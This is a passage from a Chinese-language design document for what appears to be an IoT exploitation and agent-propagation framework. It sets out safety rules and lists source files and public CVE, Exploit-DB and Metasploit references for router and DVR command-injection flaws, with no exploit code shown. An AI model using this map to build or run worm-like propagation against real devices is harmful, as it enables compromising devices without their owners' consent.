3. **不自动打默认口令**：Huawei 的 Digest/Realtek/AVTECH 等认证场景用显式操作者 profile；`auth_required` 不触发字典攻击。TBK 的固定 `uid=1` 仅是公开 PoC 的协议字段，不扩展为口令尝试。
4. **不损伤设备**：避免前台阻塞 UPnP/单线程 daemon；Realtek 用随机临时端口并尽力删除映射；不删 `/tmp` 共享诊断文件；只清理自己创建的精确路径。
5. **不泄露机密**：文档/日志/报告不含真实 token、口令、enrollment secret、Digest nonce/response、私有密钥；bootstrap agent 二进制按机密制品处理；测试夹具只放假值。
6. **错误要诚实**：`Success=true` 只由本次证明触发；盲执行只写 `exploited`；未知架构/缺工具/内存不足写 `exploited` + 原因，不写 `delivered`；mock 通过只证明协议与实现逻辑，不证明真实固件可利用或 agent 可运行。
7. **清理与回滚**：worker 只删除自己上传的 artifact；插件只删除自己创建的唯一临时文件/端口映射；失败不无限重试、不重启设备。

---

## 9. 参考来源

### 9.1 仓库静态证据

- [internal/propagation/exploit/types.go](../internal/propagation/exploit/types.go#L37-L132)
- [internal/propagation/exploit/registry.go](../internal/propagation/exploit/registry.go#L68-L114)
- [internal/propagation/exploit/enumerator.go](../internal/propagation/exploit/enumerator.go#L41-L187)
- [internal/propagation/exploit/tbk_dvr.go](../internal/propagation/exploit/tbk_dvr.go#L87-L199)
- [internal/propagation/exploit/dlink_dir823x.go](../internal/propagation/exploit/dlink_dir823x.go#L74-L161)
- [internal/propagation/exploit/http_client.go](../internal/propagation/exploit/http_client.go#L24-L75)
- [internal/propagation/exploit/conn_executor.go](../internal/propagation/exploit/conn_executor.go#L17-L110)
- [internal/propagation/exploit/shellshock.go](../internal/propagation/exploit/shellshock.go#L221-L292)
- [internal/propagation/exploit/tbk_dvr_test.go](../internal/propagation/exploit/tbk_dvr_test.go#L14-L215)
- [internal/propagation/exploit/dlink_dir823x_test.go](../internal/propagation/exploit/dlink_dir823x_test.go#L14-L210)
- [internal/propagation/artifact.go](../internal/propagation/artifact.go#L20-L149)
- [cmd/propagator-worker/main.go](../cmd/propagator-worker/main.go#L289-L410)
- [cmd/propagator-worker/main.go](../cmd/propagator-worker/main.go#L470-L476)
- [cmd/propagator-worker/main.go](../cmd/propagator-worker/main.go#L510-L685)
- [cmd/agent/main.go](../cmd/agent/main.go#L19-L74)
- [scripts/build-all.ps1](../scripts/build-all.ps1#L49-L111)
- [scripts/build-bootstrapped-agent.ps1](../scripts/build-bootstrapped-agent.ps1#L37-L56)
- [go.mod](../go.mod#L1-L10)
- [research/RESEARCH-IOT-VULNS.md](RESEARCH-IOT-VULNS.md)

### 9.2 公开漏洞与 PoC 资料

- CVE 记录（MITRE CVE Services API / CVE Program）：[CVE-2017-17215](https://cveawg.mitre.org/api/cve/CVE-2017-17215)、[CVE-2014-8361](https://cveawg.mitre.org/api/cve/CVE-2014-8361)、[CVE-2018-10561](https://cveawg.mitre.org/api/cve/CVE-2018-10561)、[CVE-2018-10562](https://cveawg.mitre.org/api/cve/CVE-2018-10562)、[CVE-2016-20017](https://cveawg.mitre.org/api/cve/CVE-2016-20017)、[CVE-2016-20016](https://cveawg.mitre.org/api/cve/CVE-2016-20016)、[CVE-2024-3721](https://cveawg.mitre.org/api/cve/CVE-2024-3721)、[CVE-2024-12847](https://cveawg.mitre.org/api/cve/CVE-2024-12847)、[CVE-2016-6277](https://cveawg.mitre.org/api/cve/CVE-2016-6277)、[CVE-2025-34043](https://cveawg.mitre.org/api/cve/CVE-2025-34043)、[CVE-2016-15047](https://cveawg.mitre.org/api/cve/CVE-2016-15047)、[CVE-2017-18368](https://cveawg.mitre.org/api/cve/CVE-2017-18368)、[CVE-2015-2051](https://cveawg.mitre.org/api/cve/CVE-2015-2051)、[CVE-2023-1389](https://cveawg.mitre.org/api/cve/CVE-2023-1389)、[CVE-2021-36260](https://cveawg.mitre.org/api/cve/CVE-2021-36260)
- Huawei：[Check Point Research — Huawei Home Routers in Botnet Recruitment](https://research.checkpoint.com/2017/good-zero-day-skiddie/)；[Exploit-DB 43414](https://www.exploit-db.com/exploits/43414)；[HG532e 实证报告](https://github.com/bsiamer/hg532e-root-shell)
- Realtek：[Metasploit `realtek_miniigd_upnp_exec_noauth`](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/modules/exploits/linux/http/realtek_miniigd_upnp_exec_noauth.rb)；[ZDI-15-155](http://www.zerodayinitiative.com/advisories/ZDI-15-155/)；[SANS ISC port 52869](https://dev-isc.sans.edu/data/port/52869)
- GPON：[Exploit-DB 44576](https://www.exploit-db.com/exploits/44576)；[Ostorlab `cve_2018_10561.py`](https://raw.githubusercontent.com/Ostorlab/agent_asteroid/refs/heads/main/agent/exploits/cve_2018_10561.py)；[ExiaHan/GPON](https://github.com/ExiaHan/GPON)
- D-Link DSL-2750B：[Metasploit `dlink_dsl2750b_exec_noauth`](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/modules/exploits/linux/http/dlink_dsl2750b_exec_noauth.rb)；[Exploit-DB 44760](https://www.exploit-db.com/exploits/44760)；[Full Disclosure 2016/02/53](https://seclists.org/fulldisclosure/2016/Feb/53)
- MVPower/JAWS：[Metasploit `mvpower_dvr_shell_exec`](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/modules/exploits/linux/http/mvpower_dvr_shell_exec.rb)；[模块文档](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/exploit/linux/http/mvpower_dvr_shell_exec.md)；[Exploit-DB 41471](https://www.exploit-db.com/exploits/41471)
- TBK：[netsecfish/tbk_dvr_command_injection](https://github.com/netsecfish/tbk_dvr_command_injection)；[蜜罐捕获请求分析（gelusus/wxvl）](https://github.com/gelusus/wxvl/blob/main/doc/2025-07/%E8%9C%9C%E7%BD%90%E6%8D%95%E8%8E%B7%E4%B8%80%E4%B8%AA%E8%87%AA%E5%8A%A8%E5%8C%96%E6%BC%8F%E6%B4%9E%E6%94%BB%E5%87%BB%E7%9A%84%E6%9C%BA%E5%99%A8%E4%BA%BA%E7%A8%8B%E5%BA%8F.md)；[SecPod — Nexcorium](https://www.secpod.com/blog/inside-nexcorium-how-cve-2024-3721-fuels-a-new-wave-of-mirai-based-ddos-botnets)
- P1 Netgear DGN1000：[Exploit-DB 43055](https://www.exploit-db.com/exploits/43055)；Netgear 多型号：[CVE-2016-6277](https://cveawg.mitre.org/api/cve/CVE-2016-6277)
- P1 Vacron：[SSD Advisory — Vacron NVR RCE（2017 原始披露）](https://ssd-disclosure.com/ssd-advisory-vacron-nvr-remote-command-execution/)
- P1 AVTECH：[Exploit-DB 40500（多项漏洞与 CloudSetup.cgi）](https://www.exploit-db.com/exploits/40500)
- P1 Zyxel：[Unit 42 — 针对企业无线演示/显示系统的 Mirai 变种](https://unit42.paloaltonetworks.com/new-mirai-variant-targets-enterprise-wireless-presentation-display-systems/)
- P1 D-Link HNAP：[Metasploit `dlink_hnap_header_exec_noauth`](https://raw.githubusercontent.com/rapid7/metasploit-framework/4.16.52/modules/exploits/linux/http/dlink_hnap_header_exec_noauth.rb)；[D-Link SAP10051](https://supportannouncement.us.dlink.com/security/publication.aspx?name=SAP10051)
- P1 TP-Link：[Tenable TRA-2023-11](https://www.tenable.com/security/research/tra-2023-11)；[CVE-2023-1389](https://cveawg.mitre.org/api/cve/CVE-2023-1389)；[Security Affairs 对 CVE-2023-33538 野外尝试的分析](https://securityaffairs.com/191040/hacking/cve-2023-33538-under-attack-for-a-year-but-exploitation-still-unsuccessful.html)
- P1 Tenda：[Exploit-DB 44253](https://www.exploit-db.com/exploits/44253)；[FreeBuf 漏洞分析](https://www.freebuf.com/articles/others-articles/166869.html)
- P1 Hikvision：[Rapid7 Analysis: CVE-2021-36260](https://www.rapid7.com/blog/post/ra-cve-2021-36260-analysis/)；[Hikvision 安全公告](https://www.hikvision.com/en/support/cybersecurity/security-advisory/security-notification-command-injection-vulnerability-in-some-hikvision-products/)
- P1 Dahua：[Full Disclosure — Dahua Authentication bypass](https://seclists.org/fulldisclosure/2021/Oct/13)；[Dahua DHCC-SA-202106-001](https://www.dahuasecurity.com/about-dahua/trust-center/dahua-psirt/dhcc-sa-202106-001:security-advisory---identity-authentication-bypass-vulnerability-found-in-some-dahua-products)

> 备注：网页资料存在时间差与二次转述；本文以 CVE CNA 记录、公开 Metasploit/EDB/厂商/研究者原文与可复现请求形态优先。P1 表中的固件/型号范围在实现前仍应以对应公告逐项复核。
